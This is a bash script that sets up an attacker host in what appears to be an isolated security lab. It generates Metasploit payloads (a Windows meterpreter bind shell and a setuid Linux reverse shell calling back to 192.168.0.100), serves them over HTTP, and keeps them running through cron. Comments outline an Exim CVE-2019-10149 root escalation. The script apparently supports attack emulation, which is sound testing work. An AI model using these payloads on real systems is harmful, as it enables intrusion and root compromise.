#!/bin/bash

echo "Bootstrapping attacker"
sudo systemctl stop NetworkManager.service

su vagrant -c 'msfrpcd -P msfpassword'

# Host the Windows meterpreter payload that the wp_ninja exploit pulls onto the
# target. The lab has no internet, so the payload is served from the attacker
# instead of a public URL (bind_tcp on 4444, matching exploit_wp_ninja).
PAYLOAD_DIR=/opt/payloads
mkdir -p "$PAYLOAD_DIR"
msfvenom -p windows/meterpreter/bind_tcp LPORT=4444 -f exe -o "$PAYLOAD_DIR/windows_bind_meterpreter_4444.exe"

# x64 reverse shell for the Exim CVE-2019-10149 privesc. The emulation wrapper
# downloads this to the target, SMTP-injects ${run{}} to make it SUID root,
# then executes it — it connects back to a multi/handler on the attacker
# (see privesc_exim_deliver_message). LHOST is hardcoded to the lab's attacker
# IP; LPORT 8183 avoids collisions with the apport (8181) and windscribe (8182)
# reverse handlers.
msfvenom -p linux/x64/shell_reverse_tcp LHOST=192.168.0.100 LPORT=8183 PrependSetuid=true PrependSetgid=true -f elf -o "$PAYLOAD_DIR/linux_x64_reverse_shell_8183.elf"

setsid python3 -m http.server 8000 --bind 0.0.0.0 --directory "$PAYLOAD_DIR" </dev/null >/var/log/payload-http.log 2>&1 &

# Persist the payload server and msfrpcd across reboots.
(crontab -l 2>/dev/null; echo "@reboot python3 -m http.server 8000 --bind 0.0.0.0 --directory $PAYLOAD_DIR </dev/null >/var/log/payload-http.log 2>&1 &") | sort -u | crontab -
(sudo -u vagrant crontab -l 2>/dev/null; echo "@reboot msfrpcd -P msfpassword") | sort -u | sudo -u vagrant crontab -

sudo apt update
sudo apt install -y lynx # lynx is a useful tool for debugging http servers
echo "accept_all_cookies=on" >> /home/vagrant/.lynxrc

#sudo apt remove -y libwacom2
#sudo apt install -y libwacom9
#sudo apt upgrade -y metasploit-framework

# partial search in console...
echo 'autoload -U up-line-or-beginning-search' >> ~/.zshrc
echo 'autoload -U down-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N up-line-or-beginning-search' >> ~/.zshrc
echo 'zle -N down-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Up]" up-line-or-beginning-search' >> ~/.zshrc
echo 'bindkey "$key[Down]" down-line-or-beginning-search' >> ~/.zshrc